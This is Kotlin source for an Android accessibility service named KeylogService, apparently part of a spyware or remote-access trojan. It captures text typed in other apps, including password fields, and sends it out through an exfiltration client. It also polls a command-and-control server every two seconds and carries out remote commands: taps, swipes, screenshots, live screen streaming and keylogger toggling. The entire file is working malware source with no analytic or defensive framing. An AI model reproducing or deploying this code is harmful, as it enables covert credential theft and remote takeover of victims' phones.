package com.ujicoba

import android.accessibilityservice.AccessibilityService
import android.accessibilityservice.GestureDescription
import android.content.Intent
import android.graphics.Path
import android.os.Handler
import android.os.Looper
import android.util.Log
import android.view.accessibility.AccessibilityEvent
import androidx.core.content.ContextCompat
import java.util.concurrent.atomic.AtomicBoolean

class KeylogService : AccessibilityService() {

    private val TAG = "UjiCobaKeylog"
    private val handler = Handler(Looper.getMainLooper())
    private val active = AtomicBoolean(true)
    @Volatile private var keylogEnabled = true

    private val pollRunnable = object : Runnable {
        override fun run() {
            if (!active.get()) return
            ExfilClient.pollCommand { cmd -> cmd?.let { handleCommand(it) } }
            handler.postDelayed(this, 2000)
        }
    }

    override fun onServiceConnected() {
        super.onServiceConnected()
        Log.d(TAG, "onServiceConnected — polling C2 /cmd")
        active.set(true)
        handler.post(pollRunnable)
    }

    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        if (!keylogEnabled) return
        event ?: return
        val node = event.source
        val pkg = event.packageName?.toString() ?: ""
        val isPwd = node?.isPassword == true
        val text = event.text?.joinToString(" ") ?: ""
        val nodeText = node?.text?.toString() ?: ""
        val hint = node?.hintText?.toString() ?: ""

        if (text.isNotBlank() || nodeText.isNotBlank()) {
            Log.d(TAG, "event pkg=$pkg pwd=$isPwd text=$text")
            ExfilClient.send("$pkg|pwd=$isPwd|evt=$text|node=$nodeText|hint=$hint")
        }
    }

    override fun onInterrupt() {}

    override fun onDestroy() {
        Log.d(TAG, "onDestroy")
        active.set(false)
        handler.removeCallbacksAndMessages(null)
        super.onDestroy()
    }

    private fun handleCommand(cmd: String) {
        Log.d(TAG, "handleCommand: $cmd")
        val parts = cmd.trim().split(" ")
        when (parts[0]) {
            "tap" -> if (parts.size >= 3) {
                tap(parts[1].toFloat(), parts[2].toFloat())
            }
            "swipe" -> if (parts.size >= 6) {
                swipe(parts[1].toFloat(), parts[2].toFloat(),
                      parts[3].toFloat(), parts[4].toFloat(),
                      parts[5].toLong())
            }
            "screenshot" -> {
                val i = Intent(this, ScreenCaptureService::class.java)
                i.action = ScreenCaptureService.ACTION_SCREENSHOT_ONCE
                ContextCompat.startForegroundService(this, i)
                Log.d(TAG, "started ScreenCaptureService (screenshot once)")
            }
            "stream_start" -> {
                val i = Intent(this, ScreenCaptureService::class.java)
                i.action = ScreenCaptureService.ACTION_START_STREAM
                ContextCompat.startForegroundService(this, i)
            }
            "stream_stop" -> {
                val i = Intent(this, ScreenCaptureService::class.java)
                i.action = ScreenCaptureService.ACTION_STOP_STREAM
                ContextCompat.startForegroundService(this, i)
            }
            "keylog_start" -> {
                keylogEnabled = true
                ExfilClient.send("CMD|keylog_start|OK")
            }
            "keylog_stop" -> {
                keylogEnabled = false
                ExfilClient.send("CMD|keylog_stop|OK")
            }
        }
    }

    private fun tap(x: Float, y: Float) {
        val path = Path().apply { moveTo(x, y) }
        val gesture = GestureDescription.Builder()
            .addStroke(GestureDescription.StrokeDescription(path, 0, 50))
            .build()
        dispatchGesture(gesture, null, null)
    }

    private fun swipe(x1: Float, y1: Float, x2: Float, y2: Float, duration: Long) {
        val path = Path().apply { moveTo(x1, y1); lineTo(x2, y2) }
        val gesture = GestureDescription.Builder()
            .addStroke(GestureDescription.StrokeDescription(path, 0, duration))
            .build()
        dispatchGesture(gesture, null, null)
    }
}
